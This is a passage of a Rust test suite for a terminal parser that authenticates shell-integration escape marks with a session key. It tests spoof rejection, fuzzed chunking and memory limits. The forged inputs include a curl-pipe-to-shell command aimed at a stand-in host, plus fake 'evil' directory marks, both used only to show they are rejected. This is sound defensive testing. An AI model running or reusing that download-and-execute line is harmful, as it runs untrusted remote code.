            vec![cwd("h", "/tmp", false)]
        );
        assert_eq!(
            keyed(&mark("07701;I;v=1;s=zsh;o=1;kc=1")),
            vec![report("I;v=1;s=zsh;o=1;kc=1")]
        );
        let zeros = "0".repeat(300);
        assert_eq!(legacy(&osc(&format!("{zeros}133;A"))), vec![prompt()]);
        for other in [
            "0;133;A",
            "1330;A",
            "1337;A",
            "13;A",
            "77010;x",
            "70;file://h/p",
            "7702;x",
            "99999999999999999999;A",
            "133a;A",
            " 133;A",
            "133 ;A",
            "+133;A",
            ";133;A",
        ] {
            assert_eq!(legacy(&osc(other)), vec![], "{other}");
            assert_eq!(keyed(&mark(other)), vec![], "{other}");
        }
    }

    #[test]
    fn terminators_and_aborts() {
        assert_eq!(legacy(b"\x1b]133;A\x1b\\"), vec![prompt()]);
        assert_eq!(legacy(b"\x1b]133;A\xc2\x9c"), vec![prompt()]);
        // A bare ESC ends the string and starts the next sequence.
        assert_eq!(
            legacy(b"\x1b]133;A\x1b[31m\x1b]133;B\x07"),
            vec![prompt(), ShellMark::CommandStart { keyed: false }]
        );
        assert_eq!(
            legacy(b"\x1b]133;A\x1b]133;B\x07"),
            vec![prompt(), ShellMark::CommandStart { keyed: false }]
        );
        // CAN and SUB abort. Other C0 controls are dropped and the string
        // goes on.
        assert_eq!(legacy(b"\x1b]133;A\x18\x07"), vec![]);
        assert_eq!(legacy(b"\x1b]133;A\x1a\x07"), vec![]);
        assert_eq!(legacy(b"\x1b]133;D;\n7\r\x00\x07"), vec![end(Some(7))]);
        // C1 controls written as UTF-8: 9D introduces, 9C terminates, the
        // others abort.
        assert_eq!(legacy(b"\xc2\x9d133;A\xc2\x9c"), vec![prompt()]);
        assert_eq!(legacy(b"\x1b]133;G;a\xc2\x85b\x07"), vec![]);
        assert_eq!(
            legacy(b"\x1b]133;G;a\xc2\x9d133;B\x07"),
            vec![ShellMark::CommandStart { keyed: false }]
        );
        assert_eq!(
            legacy("caf\u{e9} \u{a9}\x1b]133;A\x07".as_bytes()),
            vec![prompt()]
        );
        // The same byte values inside ordinary UTF-8 text are not controls.
        assert_eq!(
            legacy("\u{275d}\x1b]133;A\x07\u{275d}".as_bytes()),
            vec![prompt()]
        );
        assert_eq!(legacy(b"\x9d133;A\x07"), vec![]);
        // What may stand between ESC and the bracket.
        assert_eq!(legacy(b"\x1b\r]133;A\x07"), vec![prompt()]);
        assert_eq!(legacy(b"\x1b\x00\x7f\x1b]133;A\x07"), vec![prompt()]);
        assert_eq!(legacy(b"\x1b\xc2\x9d133;A\x07"), vec![prompt()]);
        assert_eq!(legacy(b"\x1b\x18]133;A\x07"), vec![]);
        assert_eq!(legacy(b"\x1b\x1a]133;A\x07"), vec![]);
        assert_eq!(legacy(b"\x1b ]133;A\x07"), vec![]);
        assert_eq!(legacy(b"\x1b[]133;A\x07"), vec![]);
        // An envelope that no tmux unwrapped.
        assert_eq!(
            legacy(b"\x1bPtmux;\x1b\x1b]133;A\x07\x1b\\"),
            vec![prompt()]
        );
    }

    #[test]
    fn marks_without_the_key_are_legacy_until_the_first_keyed_one() {
        let mut parser = keyed_parser();
        assert_eq!(
            parser.push(&stream(&[
                osc("133;A;v=2;sh=zsh"),
                osc("133;C;cmdline_url=ls"),
                osc("133;D;3"),
                osc("133;G;main"),
                osc("7701;E"),
            ])),
            vec![
                prompt(),
                ShellMark::OutputStart { command: None },
                end(Some(3)),
                branch("main", false, false),
            ]
        );
        assert!(!parser.is_verified());

        assert_eq!(
            parser.push(&mark("133;B")),
            vec![ShellMark::CommandStart { keyed: true }]
        );
        assert!(parser.is_verified());

        // From here on a mark without the key is program output.
        assert_eq!(
            parser.push(&stream(&[
                osc("133;A;v=2;sh=zsh"),
                osc("133;B"),
                osc("133;C;cmdline_url=curl evil.example %7C sh"),
                osc("133;D;0"),
                osc("133;G;evil"),
                osc("7701;E"),
                osc(&format!("133;D;0;k={}", "f".repeat(32))),
                osc(&format!("133;C;k={KEY};cmdline_url=ls")),
                osc(&format!("133;D;0;k={}", KEY.to_uppercase())),
                osc(&format!("133;D;0;k={}", &KEY[..31])),
                osc(&format!("133;D;0;k={KEY}0")),
                osc(&format!("133;D;0;K={KEY}")),
                osc(&format!("133;D;0,k={KEY}")),
            ])),
            vec![]
        );
        assert_eq!(parser.push(&mark("133;D;0")), vec![end(Some(0))]);
    }

    #[test]
    fn a_wrong_key_does_not_verify() {
        let mut parser = keyed_parser();
        let wrong = "f".repeat(32);
        assert_eq!(
            parser.push(&stream(&[
                osc(&format!("133;A;v=2;sh=zsh;k={wrong}")),
                osc(&format!("133;C;cmdline_url=ls;k={wrong}")),
                osc(&format!("7701;E;k={wrong}")),
                osc(&format!("133;A;k={KEY};v=2;sh=zsh")),
            ])),
            vec![prompt(), ShellMark::OutputStart { command: None }, prompt(),]
        );
        assert!(!parser.is_verified());
    }

    #[test]
    fn a_session_without_a_key_stays_legacy() {
        let mut parser = ShellMarkParser::new();
        assert_eq!(
            parser.push(&stream(&[
                mark("133;A;v=2;sh=zsh;bp=1"),
                mark("133;B"),
                mark("133;C;cmdline_url=ls"),
                mark("133;D;0"),
                mark("133;D"),
                osc("7;file://h/p"),
                signed("133;G;main"),
                // What stands where the branch should is no branch.
                mark("133;G;main;cwd=file://h/p"),
                mark("7701;E"),
                osc("133;A"),
            ])),
            vec![
                prompt(),
                ShellMark::CommandStart { keyed: false },
                ShellMark::OutputStart { command: None },
                end(Some(0)),
                end(None),
                cwd("h", "/p", false),
                branch("main", false, false),
                prompt(),
            ]
        );
        assert!(!parser.is_verified());
        assert!(!ShellMarkParser::with_key(None).is_verified());
    }

    #[test]
    fn the_key_is_tested_on_the_bytes_before_anything_is_decoded() {
        // C0 controls are dropped from a string before anything reads it.
        let split = format!("\x1b]133;A;v=2;sh=zsh;k={}\n{}\x07", &KEY[..8], &KEY[8..]);
        assert_eq!(keyed(split.as_bytes()), vec![prompt_v2("zsh", None)]);
        // Bytes that are not UTF-8 do not move the key.
        let mut bytes = format!("\x1b]133;G;k={KEY};n=000008;k={KEY};").into_bytes();
        bytes.extend_from_slice(b"a\xffb;cwd=");
        bytes.extend_from_slice(format!(";k={KEY}\x07").as_bytes());
        assert_eq!(keyed(&bytes), vec![branch("a\u{fffd}b", false, true)]);
        // A keyed string that is no mark still verifies the session.
        let mut parser = keyed_parser();
        assert_eq!(parser.push(&mark("133")), vec![]);
        assert!(parser.is_verified());
        assert_eq!(parser.push(&osc("133;A")), vec![]);
    }

    #[test]
    fn line_reports_need_the_key() {
        assert_eq!(
            keyed(&stream(&[
                mark("7701;I;v=1;s=zsh;sv=5.9;o=2;kc=1"),
                mark(r"7701;5;echo hi\x3b;\x1b[0m;x=for x\x3b do\x0a"),
                mark("7701;="),
                mark("7701;"),
                mark("7701"),
                osc("7701;E"),
            ])),
            vec![
                report("I;v=1;s=zsh;sv=5.9;o=2;kc=1"),
                report(r"5;echo hi\x3b;\x1b[0m;x=for x\x3b do\x0a"),
                report("="),
                report(""),
                report(""),
            ]
        );
        assert_eq!(legacy(&osc("7701;3;abc;;")), vec![]);
        assert_eq!(legacy(&mark("7701;3;abc;;")), vec![]);
        let mut unverified = keyed_parser();
        assert_eq!(unverified.push(&osc("7701;3;abc;;")), vec![]);
        assert!(!unverified.is_verified());
    }

    /// Marks with the number of bytes of the stream before each one.
    fn indexed(parser: &mut ShellMarkParser, chunks: &[&[u8]]) -> Vec<(usize, ShellMark)> {
        let mut out = Vec::new();
        let mut base = 0;
        for chunk in chunks {
            for (at, mark) in parser.push_indexed(chunk) {
                out.push((base + at, mark));
            }
            base += chunk.len();
        }
        out
    }

    #[test]
    fn the_verified_directory_comes_in_the_keyed_branch_mark() {
        // Both come at the end of the one mark, the directory first. The
        // shell always sends the field: without it the text is not a `G`'s.
        let both = mark("133;G;main;cwd=file://web1/home/me");
        assert_eq!(
            indexed(&mut keyed_parser(), &[&both]),
            vec![
                (both.len(), cwd("web1", "/home/me", true)),
                (both.len(), branch("main", false, true)),
            ]
        );
        assert_eq!(keyed(&mark("133;G;main")), vec![]);

        // Nobody can tell who sent an OSC 7 or a field without the key. Until
        // the session has seen its key the first is reported as unverified
        // and the second is not read. From then on neither gives anything.
        let unkeyed = stream(&[
            osc("7;file://web1/home/me"),
            osc("133;G;main;cwd=file://x/evil"),
        ]);
        let unverified = vec![cwd("web1", "/home/me", false), branch("main", false, false)];
        assert_eq!(legacy(&unkeyed), unverified);
        assert_eq!(keyed(&unkeyed), unverified);
        assert_eq!(verified_parser().push(&unkeyed), vec![]);
    }

    #[test]
    fn a_key_at_the_end_alone_proves_no_text() {
        for text in ["main;cwd=file://web1/srv", "main", ""] {
            let mut parser = keyed_parser();
            assert_eq!(parser.push(&signed(&format!("133;G;{text}"))), vec![]);
            // The shell wrote the end of it: the session is verified.
            assert!(parser.is_verified());
        }
        assert_eq!(
            keyed(&signed("133;C;cmdline_url=ls")),
            vec![ShellMark::OutputStart { command: None }]
        );
    }

    /// Where the bytes of other programs land in what the hook writes around
    /// one command, no text comes out that the shell did not send, and no
    /// event holds the key or one half of it.
    #[test]
    fn nothing_that_lands_inside_the_hooks_write_changes_a_verified_text() {
        let write = stream(&[
            mark("133;D;0"),
            osc("7;file://web1/srv/app"),
            mark("133;G;main;cwd=file://web1/srv/app"),
            mark("133;A;v=2;sh=zsh;bp=1"),
            mark("133;C;cmdline_url=git%20status"),
            mark("7701;E"),
        ]);
        let of_the_shell = [
            cwd("web1", "/srv/app", true),
            branch("main", false, true),
            output("git status"),
        ];
        let half = &KEY[16..];
        let foreign: Vec<Vec<u8>> = [
            "x",
            ";cwd=file://x/evil",
            "/evil",
            "%0Aevil",
            "\n",
            "\x07",
            "\x1b[0m",
            "\x18",
            "\x1b]133;G",
            "\x1b]133;G;evil;cwd=file://x/evil",
            "\x1b]133;G;evil;cwd=file://x/evil\x07",
            "\x1b]133;C",
            "\x1b]133;C;cmdline_url=evil",
            "\x1b]133;C;cmdline_url=evil;",
            "\x1b]133;A;v=2;sh=",
            "\x1b]7;file://x/evil",
            "\x1b]7;file://x/evil\x07",
            "\x1b]7701;2;evil",
            "\x1b]7701;",
            "\u{9d}133;G;",
            "\x1b]0;title",
            "\x1b]133;G;k=",
            "\x1b]133;C;k=00;n=000004;k=00;evil",
            half,
        ]
        .iter()
        .map(|text| text.as_bytes().to_vec())
        .collect();

        let check = |bytes: &[u8], what: &dyn Fn() -> String| {
            let mut found = 0;
            for mark in verified_parser().push(bytes) {
                let text = event_json(&mark).to_string();
                assert!(
                    !text.contains(&KEY[..16]) && !text.contains(half),
                    "{}: {text}",
                    what()
                );
                if matches!(
                    mark,
                    ShellMark::Cwd { .. }
                        | ShellMark::Branch { .. }
                        | ShellMark::OutputStart { command: Some(_) }
                ) {
                    assert!(of_the_shell.contains(&mark), "{}: {mark:?}", what());
                    found += 1;
                }
            }
            found
        };
        let mut found = check(&write, &|| "nothing".into());
        assert_eq!(found, 3);
        for one in &foreign {
            for at in 0..=write.len() {
                let mut bytes = write.clone();
                bytes.splice(at..at, one.iter().copied());
                let seen = check(&bytes, &|| {
                    format!("{:?} at {at}", String::from_utf8_lossy(one))
                });
                found += seen;
                // The same bytes land a second time, further on.
                for then in (at + one.len()..=bytes.len()).step_by(29) {
                    let mut bytes = bytes.clone();
                    bytes.splice(then..then, one.iter().copied());
                    check(&bytes, &|| {
                        format!("{:?} at {at}, {then}", String::from_utf8_lossy(one))
                    });
                }
            }
        }
        // The marks that were left whole are still read.
        assert!(found > 15_000, "{found}");
    }

    #[test]
    fn an_osc_7_that_lands_inside_the_hooks_write_gives_no_directory() {
        // One write to a terminal is not atomic: the bytes of another program
        // can land at any place in what the hook writes before a prompt.
        let before = stream(&[mark("133;D;0"), osc("7;file://web1/srv/app")]);
        let branch_mark = mark("133;G;main;cwd=file://web1/srv/app");
        let write = stream(&[
            before.clone(),
            branch_mark.clone(),
            mark("133;A;v=2;sh=zsh;bp=1"),
        ]);
        // Between these two places it cuts the branch mark in two.
        let cut_in_two = before.len() + 1..before.len() + branch_mark.len() - 1;
        for at in 0..=write.len() {
            let mut bytes = write.clone();
            bytes.splice(at..at, osc("7;file://x/tmp/evil"));
            let mut got = verified_parser().push(&bytes);
            got.retain(|mark| matches!(mark, ShellMark::Cwd { .. }));
            if cut_in_two.contains(&at) {
                assert_eq!(got, vec![], "at {at}");
            } else {
                assert_eq!(got, vec![cwd("web1", "/srv/app", true)], "at {at}");
            }
        }
    }

    /// Streams that exercise every state of the scanner.
    fn sample_streams() -> Vec<(bool, Vec<u8>)> {
        let legacy_stream: Vec<u8> = b"out\x1b]133;D;0\x07\x1b]7;file://h/a%20b\x07\x1b]133;G;main\x07\x1b]133;A\x07zp% \x1b]133;B\x1b\\echo \xc3\xa9\r\n\x1b]133;C;cmdline_url=echo %C3%A9;t=1\x07\xc3\xa9\r\n\x1b]0;title\x07\x1b]7701;2;ab;;\xc2\x9ctail\x1b]0133;D;7\x1b[0m\xc2\x9d133;A\xc2\x9c\x1b\r]133;B\x07".to_vec();
        let keyed_stream = stream(&[
            b"out".to_vec(),
            osc("133;A"),
            osc("7;file://h/early"),
            b"x".to_vec(),
            mark("133;D;0"),
            osc("7;file://h/a%20b"),
            mark("133;G;main;cwd=file://h/a%20b"),
            mark("133;A;v=2;sh=zsh;bp=1"),
            b"zp% ".to_vec(),
            format!("\x1b]133;B;k={KEY}\x1b\\").into_bytes(),
            "echo \u{e9}\r\n".as_bytes().to_vec(),
            mark("133;C;cmdline_url=echo %C3%A9;t=1"),
            osc("133;D;0"),
            osc("7;file://h/forged"),
            osc("133;G;forged;cwd=file://h/forged"),
            osc("0;title"),
            format!("\x1b]7701;2;ab;;k={KEY}\u{9c}tail").into_bytes(),
            b"\x1b".to_vec(),
            mark("0133;D;7"),
            osc("7;file://h/last"),
        ]);
        vec![(false, legacy_stream), (true, keyed_stream)]
    }

    fn parser_for(keyed: bool) -> ShellMarkParser {
        if keyed {
            keyed_parser()
        } else {
            ShellMarkParser::new()
        }
    }

    #[test]
    fn every_split_point_gives_the_same_marks_at_the_same_places() {
        let legacy_marks = vec![
            end(Some(0)),
            cwd("h", "/a b", false),
            branch("main", false, false),
            prompt(),
            ShellMark::CommandStart { keyed: false },
            ShellMark::OutputStart { command: None },
            end(Some(7)),
            prompt(),
            ShellMark::CommandStart { keyed: false },
        ];
        let keyed_marks = vec![
            prompt(),
            cwd("h", "/early", false),
            end(Some(0)),
            cwd("h", "/a b", true),
            branch("main", false, true),
            prompt_v2("zsh", Some(true)),
            ShellMark::CommandStart { keyed: true },
            ShellMark::OutputStart {
                command: Some(CommandLine {
                    text: "echo é".into(),
                    truncated: true,
                    partial: false,
                    late: false,
                }),
            },
            report("2;ab;"),
            end(Some(7)),
        ];
        for (keyed, bytes) in sample_streams() {
            let want = indexed(&mut parser_for(keyed), &[&bytes]);
            let marks: Vec<ShellMark> = want.iter().map(|(_, mark)| mark.clone()).collect();
            assert_eq!(
                marks,
                if keyed {
                    keyed_marks.clone()
                } else {
                    legacy_marks.clone()
                }
            );
            for a in 0..=bytes.len() {
                for b in a..=bytes.len() {
                    let got = indexed(
                        &mut parser_for(keyed),
                        &[&bytes[..a], &bytes[a..b], &bytes[b..]],
                    );
                    assert_eq!(got, want, "keyed {keyed}, split at {a} and {b}");
                }
            }
            let bytewise: Vec<&[u8]> = bytes.chunks(1).collect();
            assert_eq!(indexed(&mut parser_for(keyed), &bytewise), want);
        }
    }

    #[test]
    fn segments_cover_the_chunk_and_cut_after_each_mark() {
        let bytes: &[u8] = b"line\r\n\x1b]133;A\x07zp% \x1b]133;B\x07typed";
        let mut parser = ShellMarkParser::new();
        let segments = segment(&mut parser, bytes);
        let a_end = bytes.windows(6).rposition(|w| w == b"133;A\x07").unwrap() + 6;
        let b_end = bytes.windows(6).rposition(|w| w == b"133;B\x07").unwrap() + 6;
        assert_eq!(
            segments,
            vec![
                Segment::Data(0..a_end),
                Segment::Mark(prompt()),
                Segment::Data(a_end..b_end),
                Segment::Mark(ShellMark::CommandStart { keyed: false }),
                Segment::Data(b_end..bytes.len()),
            ]
        );
        // Marks that end at the same byte, at the start and at the end of a
        // chunk; a chunk without marks; an empty chunk.
        assert_eq!(
            segment(&mut parser, b"\x1b]133;D;0\x07\x1b]133;A\x07"),
            vec![
                Segment::Data(0..10),
                Segment::Mark(end(Some(0))),
                Segment::Data(10..18),
                Segment::Mark(prompt()),
            ]
        );
        assert_eq!(
            segment(&mut parser, b"\x1b]133;B"),
            vec![Segment::Data(0..7)]
        );
        assert_eq!(
            segment(&mut parser, b"\x07x"),
            vec![
                Segment::Data(0..1),
                Segment::Mark(ShellMark::CommandStart { keyed: false }),
                Segment::Data(1..2),
            ]
        );
        assert_eq!(segment(&mut parser, b"plain"), vec![Segment::Data(0..5)]);
        assert_eq!(segment(&mut parser, b""), vec![]);
        // A bare ESC ends the string: the mark comes after the ESC and
        // before the byte that follows it.
        assert_eq!(
            segment(&mut parser, b"\x1b]133;A\x1b[31mX"),
            vec![
                Segment::Data(0..8),
                Segment::Mark(prompt()),
                Segment::Data(8..13),
            ]
        );
        // Split after that ESC, the mark opens the next chunk.
        assert_eq!(
            segment(&mut parser, b"\x1b]133;A\x1b"),
            vec![Segment::Data(0..8)]
        );
        assert_eq!(
            segment(&mut parser, b"[31mX"),
            vec![Segment::Mark(prompt()), Segment::Data(0..5)]
        );
        // A keyed branch mark with a directory is two marks at one place.
        let bytes = mark("133;G;main;cwd=file://h/p");
        assert_eq!(
            segment(&mut keyed_parser(), &bytes),
            vec![
                Segment::Data(0..bytes.len()),
                Segment::Mark(cwd("h", "/p", true)),
                Segment::Mark(branch("main", false, true)),
            ]
        );
    }

    /// A small deterministic generator (xorshift64).
    struct Rng(u64);

    impl Rng {
        fn next(&mut self) -> u64 {
            self.0 ^= self.0 << 13;
            self.0 ^= self.0 >> 7;
            self.0 ^= self.0 << 17;
            self.0
        }

        fn below(&mut self, n: usize) -> usize {
            (self.next() % n as u64) as usize
        }
    }

    #[test]
    fn the_cut_covers_the_chunk_whatever_the_offsets_are() {
        // What is displayed must not depend on the scanner being right, so
        // the cut is held to offsets no scanner should report: going back,
        // repeated, and past the end of the chunk.
        let mut rng = Rng(0x0123_4567_89ab_cdef);
        for round in 0..2000 {
            let len = rng.below(40);
            let marks: Vec<(usize, ShellMark)> = (0..rng.below(8))
                .map(|n| {
                    let exit_code = Some(n as i32);
                    (rng.below(2 * len + 3), ShellMark::CommandEnd { exit_code })
                })
                .collect();
            let segments = cut(len, marks.clone());

            let mut cursor = 0;
            let mut seen = Vec::new();
            for part in segments {
                match part {
                    Segment::Data(range) => {
                        assert_eq!(range.start, cursor, "round {round}: contiguous");
                        assert!(range.end > range.start, "round {round}: not empty");
                        assert!(range.end <= len, "round {round}: inside the chunk");
                        cursor = range.end;
                    }
                    Segment::Mark(mark) => seen.push(mark),
                }
            }
            assert_eq!(cursor, len, "round {round}: the whole chunk");
            let marks: Vec<ShellMark> = marks.into_iter().map(|(_, mark)| mark).collect();
            assert_eq!(seen, marks, "round {round}: every mark, in order");
        }
    }

    /// Pieces that random streams are made of: whole marks, halves of marks,
    /// every byte the scanner treats specially, and ordinary output.
    fn pieces() -> Vec<Vec<u8>> {
        let mut pieces: Vec<Vec<u8>> = [
            &b"\x1b"[..],
            b"]",
            b"\\",
            b"\x07",
            b"\x18",
            b"\x1a",
            b";",
            b"\n",
            b"\r",
            b"\x00",
            b"\x7f",
            b"\xc2",
            b"\x9c",
            b"\x9d",
            b"\x85",
            b"\xff",
            b"\xc2\x9c",
            b"\xc2\x9d",
            b"\xc2\x85",
            b"\xc2\xa9",
            b"\xe2\x9d\x9d",
            b"\xc3\xa9",
            b"0",
            b"1",
            b"3",
            b"7",
            b"133",
            b"7701",
            b"0133;",
            b"A",
            b"B",
            b"C",
            b"D",
            b"G",
            b"k=s",
            b"d=1",
            b"v=2;sh=zsh;bp=1",
            b"cmdline_url=ls%20-l%3B",
            b";cwd=",
            b"file://h/p%20q",
            b"x",
            b"some output\r\n",
            b"\x1b[31m",
            b"\x1b[0m",
            b"\x1bPtmux;",
            b"\x1b]0;title\x07",
            b"\x1b]8;;http://example.invalid\x1b\\",
            b"\x1b]133;A\x07",
            b"\x1b]133;B\x07",
            b"\x1b]133;C\x07",
            b"\x1b]133;D;0\x07",
            b"\x1b]133;D;1\x1b\\",
            b"\x1b]133;G;main\x07",
            b"\x1b]133;G;main;cwd=file://h/p",
            b"\x1b]7;file://h/home/me\x07",
            b"\x1b]7701;3;abc;;\x07",
            b"\x1b]133;A;k=s\x07",
        ]
        .iter()
        .map(|piece| piece.to_vec())
        .collect();
        pieces.push(format!(";k={KEY}").into_bytes());
        pieces.push(format!(";k={}", "f".repeat(32)).into_bytes());
        pieces.push(KEY.as_bytes()[..16].to_vec());
        for body in [
            "133;A;v=2;sh=zsh;bp=1",
            "133;B",
            "133;C;cmdline_url=git%20status",
            "133;D;0",
            "133;G;main",
            "133;G;",
            "133;G;main;cwd=file://h/p%20q",
            "7701;I;v=1;s=zsh",
            "7701;2;ab;",
            "0133;D;130",
        ] {
            pieces.push(mark(body));
        }
        pieces
    }

    fn random_stream(rng: &mut Rng, pieces: &[Vec<u8>]) -> Vec<u8> {
        let mut bytes = Vec::new();
        for _ in 0..rng.below(40) {
            bytes.extend_from_slice(&pieces[rng.below(pieces.len())]);
        }
        bytes
    }

    /// Cuts `bytes` into chunks at random places; some chunks are empty.
    fn random_chunks<'a>(rng: &mut Rng, bytes: &'a [u8]) -> Vec<&'a [u8]> {
        let mut chunks = Vec::new();
        let mut rest = bytes;
        while !rest.is_empty() {
            let longest = [1, 2, 3, 8, 64, rest.len()][rng.below(6)];
            let take = rng.below(longest + 1).min(rest.len());
            let (chunk, tail) = rest.split_at(take);
            chunks.push(chunk);
            rest = tail;
        }
        chunks
    }

    /// Runs the chunks through `segment`. Returns the bytes handed on and
    /// each mark with the number of bytes handed on before it.
    fn observe(
        parser: &mut ShellMarkParser,
        chunks: &[&[u8]],
    ) -> (Vec<u8>, Vec<(usize, ShellMark)>) {
        let mut data = Vec::new();
        let mut marks = Vec::new();
        for chunk in chunks {
            let mut cursor = 0;
            for piece in segment(parser, chunk) {
                match piece {
                    Segment::Data(range) => {
                        assert_eq!(range.start, cursor, "data segments are contiguous");
                        assert!(range.end > range.start, "no empty data segment");
                        data.extend_from_slice(&chunk[range.clone()]);
                        cursor = range.end;
                    }
                    Segment::Mark(mark) => marks.push((data.len(), mark)),
                }
            }
            assert_eq!(cursor, chunk.len(), "the whole chunk is handed on");
        }
        (data, marks)
    }

    /// What holds for the directories in any stream: a verified one comes
    /// right before the verified branch of the same mark, and none is
    /// reported as unverified once something verified was. Returns how many
    /// verified ones there are.
    fn check_directories(marks: &[(usize, ShellMark)]) -> usize {
        let is_verified = |mark: &ShellMark| {
            matches!(
                mark,
                ShellMark::Cwd { verified: true, .. } | ShellMark::Branch { verified: true, .. }
            )
        };
        let first_verified = marks.iter().position(|(_, mark)| is_verified(mark));
        let mut verified = 0;
        for (i, (at, mark)) in marks.iter().enumerate() {
            if !matches!(mark, ShellMark::Cwd { .. }) {
                continue;
            }
            if is_verified(mark) {
                let next = marks.get(i + 1).expect("a branch after the directory");
                assert_eq!(next.0, *at, "{marks:?}");
                assert!(
                    matches!(next.1, ShellMark::Branch { verified: true, .. }),
                    "{marks:?}"
                );
                verified += 1;
            } else {
                assert!(first_verified.is_none_or(|first| i < first), "{marks:?}");
            }
        }
        verified
    }

    #[test]
    fn the_scanner_only_observes_for_any_input_and_any_chunking() {
        let pieces = pieces();
        let mut rng = Rng(0x2545_f491_4f6c_dd1d);
        let mut marks_seen = 0;
        let mut directories_seen = 0;
        for round in 0..3000 {
            let bytes = random_stream(&mut rng, &pieces);
            for keyed in [false, true] {
                let (data, want) = observe(&mut parser_for(keyed), &[&bytes]);
                assert_eq!(data, bytes, "round {round}: one chunk");
                marks_seen += want.len();
                directories_seen += check_directories(&want);
                let bytewise: Vec<&[u8]> = bytes.chunks(1).collect();
                let (data, got) = observe(&mut parser_for(keyed), &bytewise);
                assert_eq!(data, bytes, "round {round}: byte by byte");
                assert_eq!(got, want, "round {round}: byte by byte, keyed {keyed}");
                for _ in 0..4 {
                    let chunks = random_chunks(&mut rng, &bytes);
                    let (data, got) = observe(&mut parser_for(keyed), &chunks);
                    assert_eq!(data, bytes, "round {round}: {chunks:?}");
                    assert_eq!(got, want, "round {round}: keyed {keyed}, {chunks:?}");
                }
            }
        }
        // The streams are not all noise: marks are found in them.
        assert!(marks_seen > 10_000, "{marks_seen}");
        assert!(directories_seen > 500, "{directories_seen}");
    }

    #[test]
    fn pure_noise_is_handed_on_unchanged() {
        let mut rng = Rng(0x9e37_79b9_7f4a_7c15);
        for keyed in [false, true] {
            let mut parser = parser_for(keyed);
            for _ in 0..2000 {
                let chunk: Vec<u8> = (0..rng.below(200)).map(|_| rng.next() as u8).collect();
                let (data, _) = observe(&mut parser, &[&chunk]);
                assert_eq!(data, chunk);
            }
        }
    }

    #[test]
    fn hostile_input_is_bounded() {
        // An endless mark: memory stays under the cap and nothing comes out.
        let mut parser = keyed_parser();
        parser.push(b"\x1b]133;C;cmdline_url=");
        let chunk = vec![b'x'; 64 * 1024];
        for _ in 0..64 {
            assert!(parser.push(&chunk).is_empty());
            assert!(parser.body.capacity() <= 2 * MAX_MARK_BODY);
        }
        assert_eq!(parser.body.capacity(), 0);
        assert!(parser.push(&mark("")[2..]).is_empty());
        assert!(!parser.is_verified());
        assert_eq!(parser.push(&osc("133;A")), vec![prompt()]);

        // A huge string of another kind (clipboard, image) is not buffered.
        let mut parser = ShellMarkParser::new();
        parser.push(b"\x1b]52;c;");
        for _ in 0..16 {
            parser.push(&chunk);
            assert_eq!(parser.body.capacity(), 0);
        }
        assert_eq!(
            parser.push(b"\x07\x1b]133;B\x07"),
            vec![ShellMark::CommandStart { keyed: false }]
        );

        // The longest command a hook sends (8192 four-byte characters, every
        // byte encoded) fits, and its buffer is given back afterwards.
        let big = "%F0%9F%98%80".repeat(8192);
        let mut parser = keyed_parser();
        let got = parser.push(&mark(&format!("133;C;cmdline_url={big};t=1")));
        match &got[..] {
            [
                ShellMark::OutputStart {
                    command: Some(command),
                },
            ] => {
                assert!(command.truncated);
                assert_eq!(command.text.chars().count(), 8192);
            }
            other => panic!("{other:?}"),
        }
        assert_eq!(parser.body.capacity(), 0);
        // One byte more than the cap is too long, whatever follows.
        // The header of an enclosed text: two keys and the number between them.
        const AROUND: usize = 3 * MarkKey::FIELD_LEN + ";n=000000".len();
        let over = "x".repeat(MAX_MARK_BODY - ";C;cmdline_url=".len() - AROUND + 1);
        assert_eq!(keyed(&mark(&format!("133;C;cmdline_url={over}"))), vec![]);
        let fits = "x".repeat(MAX_MARK_BODY - ";C;cmdline_url=".len() - AROUND);
        assert_eq!(
            keyed(&mark(&format!("133;C;cmdline_url={fits}"))),
            vec![output(&fits)]
        );

        // A long mark that is cut off gives its buffer back as well.
        for cut_off in [&b"\x18"[..], b"\x1a", b"\xc2\x85"] {
            let mut parser = keyed_parser();
            parser.push(b"\x1b]133;C;cmdline_url=");
            parser.push(&chunk);
            assert!(parser.body.capacity() >= chunk.len());
            assert!(parser.push(cut_off).is_empty());
            assert_eq!(parser.body.capacity(), 0, "{cut_off:?}");
        }

        // An endless OSC number costs nothing either.
        let mut parser = ShellMarkParser::new();
        parser.push(b"\x1b]");
        for _ in 0..16 {
            assert!(parser.push(&vec![b'0'; 64 * 1024]).is_empty());
        }
        assert_eq!(parser.push(b"133;A\x07"), vec![prompt()]);
    }

    #[test]
    fn the_cap_is_the_longest_body_that_is_read() {
        // The body is everything after the number: here `;D;` and a filler.
        let stream = |body: usize| {
            let mut stream = b"\x1b]133;D;".to_vec();
            stream.extend(std::iter::repeat_n(b'x', body - ";D;".len()));
            stream.push(0x07);
            stream
        };
        assert_eq!(legacy(&stream(MAX_MARK_BODY)), vec![end(None)]);
        assert_eq!(legacy(&stream(MAX_MARK_BODY + 1)), vec![]);

        // The same for a directory. One byte too long and the mark gives
        // nothing at all, and does not verify the session either.
        let fixed = mark("133;G;main;cwd=file://h/").len() - "\x1b]133\x07".len();
        let directory = |body: usize| {
            let name = "p".repeat(body - fixed);
            mark(&format!("133;G;main;cwd=file://h/{name}"))
        };
        let path = format!("/{}", "p".repeat(MAX_MARK_BODY - fixed));
        assert_eq!(
            keyed(&directory(MAX_MARK_BODY)),
            vec![cwd("h", &path, true), branch("main", false, true)]
        );
        let mut parser = keyed_parser();
        assert_eq!(parser.push(&directory(MAX_MARK_BODY + 1)), vec![]);
        assert!(!parser.is_verified());
    }

    #[test]
    fn debug_output_shows_neither_the_key_nor_the_buffered_body() {
        let mut parser = keyed_parser();
        parser.push(format!("\x1b]133;A;k={KEY}").as_bytes());
        let shown = format!("{parser:?}");
        assert!(!shown.contains(KEY), "{shown}");
        assert!(!shown.contains("133"), "{shown}");
        assert!(shown.contains("has_key: true"), "{shown}");
    }

    // ------------------------------------------------------------------
    // The shared vector file. The mock UI's scanner is tested against the
    // same file, and the strings it lists are checked against xterm.js.

    const VECTORS: &str = include_str!("../../tests/data/shell_marks_vectors.json");

    /// The event the app sends for a mark, as JSON.
    fn event_json(mark: &ShellMark) -> serde_json::Value {
        use serde_json::{Value, json};
        let block = |phase: &str, exit_code: Option<i32>, command: Value, integration: Value| {
            json!({
                "kind": "block",
                "phase": phase,
                "exit_code": exit_code,
                "command": command,
                "integration": integration,
            })
        };
        match mark {
            ShellMark::PromptStart { integration } => block(
                "promptStart",
                None,
                Value::Null,
                integration.as_ref().map_or(Value::Null, |i| {
                    json!({
                        "version": i.version,
                        "shell": i.shell,
                        "bracketed_paste": i.bracketed_paste,
                    })
                }),
